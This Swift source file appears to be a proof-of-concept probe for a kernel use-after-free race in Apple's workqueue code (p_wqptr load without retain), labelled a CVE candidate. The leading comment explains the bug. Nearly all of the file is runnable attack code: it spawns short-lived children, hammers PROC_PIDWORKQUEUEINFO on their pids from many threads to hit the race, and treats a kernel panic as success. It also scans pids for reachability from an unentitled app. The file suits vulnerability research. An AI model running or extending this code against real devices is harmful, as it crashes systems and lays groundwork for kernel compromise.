import Darwin
import Foundation

// MARK: - p->p_wqptr load/retain race (CVE-2026-112474 candidate)
//
// 24A446 `fill_procworkqueue()`:
//
//     wq = proc_get_wqptr(p);        // plain load, no lock, no retain
//     if (wq == NULL) return EINVAL;
//     if (!workq_lock_try(wq)) return EBUSY;
//     ... read wq->wq_* fields ...
//     workq_unlock(wq);
//
// 24B119 adds a per-proc lock at p+0x58 plus `os_ref_retain(wq)` around that
// load (`casa` try-lock, reload, `ldadd` with the os_ref saturation check),
// and `workq_exit()` now takes the same lock around its `os_atomic_xchg(
// &p->p_wqptr, NULL)` and the matching `workq_deallocate()`.  Without the
// retain, a `fill_procworkqueue()` that loads `p_wqptr` just before the exit
// path clears it keeps using the workqueue while the exiting process tears it
// down (thread-call free, thread deallocate, ticket-lock destroy, zfree of the
// `workq.wq` zone block) — a use-after-free on the workqueue object.
//
// Reachability: `proc_pidinfo(PROC_PIDWORKQUEUEINFO)` is not one of the
// entitlement-gated flavors and routes straight to `proc_pidworkqueueinfo(p)`
// -> `fill_procworkqueue(p)` for an arbitrary pid.  An unentitled app can
// therefore point the stale load at another process that is exiting.
//
// This probe spawns short-lived children that force a workqueue (a blocked
// dispatch worker, so `workq_exit` has real teardown work) and hammers
// PROC_PIDWORKQUEUEINFO on their pids from several threads while they exit.
//
// The oracle is a kernel panic, not a userspace return code: a clean
// `survived=yes` means the race was not hit in this run, not that the bug is
// absent.
enum WqPtrRace {
    private static let WORKQUEUEINFO: Int32 = 12   // PROC_PIDWORKQUEUEINFO
    private static let WQINFO_SIZE: Int32 = 16     // 4 x uint32

    private final class Ctx {
        let lock = NSLock()
        var stop = false
        var ring = [(pid: pid_t, t: UInt64)](repeating: (0, 0), count: 256)
        var ringIdx = 0
        var spawned = 0
        var spawnErr: [Int32: Int] = [:]
        var reaped = 0
        var calls = 0
        var ok = 0
        var ebusy = 0
        var esrch = 0
        var eperm = 0
        var other: [Int32: Int] = [:]
        var states: [UInt32: Int] = [:]
        var maxThreads: UInt32 = 0
        var maxRun: UInt32 = 0
        var maxBlocked: UInt32 = 0

        func stopped() -> Bool {
            lock.lock(); defer { lock.unlock() }; return stop
        }

        func publish(_ p: pid_t) {
            lock.lock()
            ring[ringIdx] = (p, DispatchTime.now().uptimeNanoseconds)
            ringIdx = (ringIdx + 1) % ring.count
            spawned += 1
            lock.unlock()
        }

        func noteSpawnError(_ e: Int32) {
            lock.lock(); spawnErr[e, default: 0] += 1; lock.unlock()
        }

        func pick() -> pid_t {
            lock.lock()
            let i = Int.random(in: 0..<ring.count)
            let s = ring[i]
            lock.unlock()
            // Only pids published in the last 250 ms are interesting: older
            // slots are either reaped or so far from the exit window that the
            // call just burns a syscall on a zombie.
            let now = DispatchTime.now().uptimeNanoseconds
            if s.pid <= 0 || now &- s.t > 250_000_000 { return 0 }
            return s.pid
        }

        func tally(_ r: Int32, _ info: [UInt32]) {
            lock.lock()
            calls += 1
            if r == WQINFO_SIZE {
                ok += 1
                if info[0] > maxThreads { maxThreads = info[0] }
                if info[1] > maxRun { maxRun = info[1] }
                if info[2] > maxBlocked { maxBlocked = info[2] }
                states[info[3], default: 0] += 1
            } else if r < 0 {
                let e = errno
                switch e {
                case EBUSY: ebusy += 1
                case ESRCH: esrch += 1
                case EPERM, EACCES: eperm += 1
                default: other[e, default: 0] += 1
                }
            } else {
                other[-1, default: 0] += 1
            }
            lock.unlock()
        }

        func noteReaped() {
            lock.lock(); reaped += 1; lock.unlock()
        }
    }

    private static func spawnChild(_ path: String, _ ctx: Ctx) -> pid_t {
        var pid: pid_t = 0
        let rc: Int32 = path.withCString { cpath in
            guard let argv0 = strdup(cpath),
                  let argv1 = strdup("--spawn-child-wq") else {
                return ENOMEM
            }
            defer { free(argv0); free(argv1) }
            var argv: [UnsafeMutablePointer<CChar>?] = [argv0, argv1, nil]
            return argv.withUnsafeMutableBufferPointer { buf in
                posix_spawn(&pid, cpath, nil, nil, buf.baseAddress, environ)
            }
        }
        if rc != 0 { ctx.noteSpawnError(rc); return 0 }
        ctx.publish(pid)
        return pid
    }

    /// One-shot reachability check for a pid we do not own.
    private static func probe(_ pid: pid_t) -> String {
        var info = [UInt32](repeating: 0, count: 4)
        let r = info.withUnsafeMutableBytes { raw in
            c_proc_pidinfo(pid, WORKQUEUEINFO, 0, raw.baseAddress!, WQINFO_SIZE)
        }
        if r == WQINFO_SIZE {
            return "ok(nthreads=\(info[0]) run=\(info[1]) blocked=\(info[2]) state=\(info[3]))"
        }
        if r >= 0 { return "short(r=\(r)) size=\(WQINFO_SIZE)" }
        return "errno=\(errno)"
    }

    /// Probe PROC_PIDWORKQUEUEINFO across a pid range to separate a blanket
    /// sandbox denial from an ownership-only gate.  A blanket denial shows
    /// EPERM for every pid (existing or not); an ownership gate shows ESRCH
    /// for absent pids and EPERM only for live pids owned by someone else.
    static func scan(count: Int) -> [String] {
        var hist: [Int32: Int] = [:]
        var short: [Int32: Int] = [:]
        var okPids: [pid_t] = []
        var epermPids: [pid_t] = []
        var esrch = 0
        var yes = 0
        var info = [UInt32](repeating: 0, count: 4)
        let top = min(max(count, 1), 4096)
        for pid in 1...pid_t(top) {
            let r = info.withUnsafeMutableBytes { raw in
                c_proc_pidinfo(pid, WORKQUEUEINFO, 0, raw.baseAddress!, WQINFO_SIZE)
            }
            if r == WQINFO_SIZE {
                yes += 1
                if okPids.count < 8 { okPids.append(pid) }
            } else if r < 0 {
                let e = errno
                hist[e, default: 0] += 1
                if e == ESRCH { esrch += 1 }
                if (e == EPERM || e == EACCES) && epermPids.count < 8 {
                    epermPids.append(pid)
                }
            } else {
                short[r, default: 0] += 1
            }
        }
        return [
            "wdqscan — PROC_PIDWORKQUEUEINFO reachability over pid 1...\(top)",
            "  ok=\(yes) esrch=\(esrch) errnoHist=\(hist) short=\(short)",
            "  okPids=\(okPids) epermPids=\(epermPids)",
            "  self=\(probe(getpid())) uid=\(getuid())",
        ]
    }

    static func run(seconds: Int, threads: Int, spawners: Int) -> [String] {
        guard let path = Bundle.main.executableURL?.path else {
            return ["wdqrace: no app executable path"]
        }
        let nthreads = min(max(threads, 1), 16)
        let nspawn = min(max(spawners, 1), 4)
        let ctx = Ctx()
        let deadline = DispatchTime.now() + .seconds(max(seconds, 1))

        var lines = [
            "wdqrace — p->p_wqptr load/retain race (CVE-2026-112474 candidate)",
            "  A 24A446 fill_procworkqueue: wq=p_wqptr then workq_lock_try (no lock, no retain)",
            "  B 24B119 p_wq_lock + os_ref_retain(wq); workq_exit takes the same lock",
            "  oracle: panic; a clean run means NOT hit",
            "  flavor=PROC_PIDWORKQUEUEINFO(12) size=16 mode=child seconds=\(seconds) threads=\(nthreads) spawners=\(nspawn)",
            "  probe self=\(probe(getpid())) pid1=\(probe(1))",
        ]

        let group = DispatchGroup()

        // ---- reaper: keep the pid space from filling with zombies ----
        group.enter()
        DispatchQueue.global(qos: .utility).async {
            defer { group.leave() }
            while !ctx.stopped() {
                var st: Int32 = 0
                let r = waitpid(-1, &st, WNOHANG)
                if r > 0 {
                    ctx.noteReaped()
                } else {
                    usleep(1000)
                }
            }
            while waitpid(-1, nil, WNOHANG) > 0 { ctx.noteReaped() }
        }

        // ---- spawners: short-lived children that own a real workqueue ----
        for _ in 0..<nspawn {
            group.enter()
            DispatchQueue.global(qos: .userInitiated).async {
                defer { group.leave() }
                while !ctx.stopped() && DispatchTime.now() < deadline {
                    _ = spawnChild(path, ctx)
                    usleep(150)
                }
            }
        }

        // ---- hammers: PROC_PIDWORKQUEUEINFO against the hot pids ----
        for _ in 0..<nthreads {
            group.enter()
            DispatchQueue.global(qos: .userInteractive).async {
                defer { group.leave() }
                var info = [UInt32](repeating: 0, count: 4)
                while !ctx.stopped() && DispatchTime.now() < deadline {
                    let pid = ctx.pick()
                    if pid == 0 { usleep(30); continue }
                    let r = info.withUnsafeMutableBytes { raw in
                        c_proc_pidinfo(pid, WORKQUEUEINFO, 0, raw.baseAddress!, WQINFO_SIZE)
                    }
                    ctx.tally(r, info)
                }
            }
        }

        // Let the workers run until the deadline, then stop them.  Stopping
        // immediately would make every worker loop exit before its first
        // iteration.
        while DispatchTime.now() < deadline { usleep(20_000) }
        ctx.lock.lock(); ctx.stop = true; ctx.lock.unlock()
        group.wait()
        ctx.lock.lock()
        let st = (spawned: ctx.spawned, reaped: ctx.reaped, calls: ctx.calls,
                  ok: ctx.ok, ebusy: ctx.ebusy, esrch: ctx.esrch, eperm: ctx.eperm,
                  other: ctx.other, spawnErr: ctx.spawnErr, states: ctx.states,
                  maxThreads: ctx.maxThreads, maxRun: ctx.maxRun, maxBlocked: ctx.maxBlocked)
        ctx.lock.unlock()

        lines.append("  spawned=\(st.spawned) reaped=\(st.reaped) calls=\(st.calls) ok=\(st.ok)"
            + " ebusy=\(st.ebusy) esrch=\(st.esrch) eperm=\(st.eperm)")
        lines.append("  other=\(st.other) spawnErr=\(st.spawnErr)")
        lines.append("  observed max nthreads=\(st.maxThreads) run=\(st.maxRun)"
            + " blocked=\(st.maxBlocked) states=\(st.states)")
        lines.append("  uid=\(getuid()) survived=yes")
        return lines
    }
}
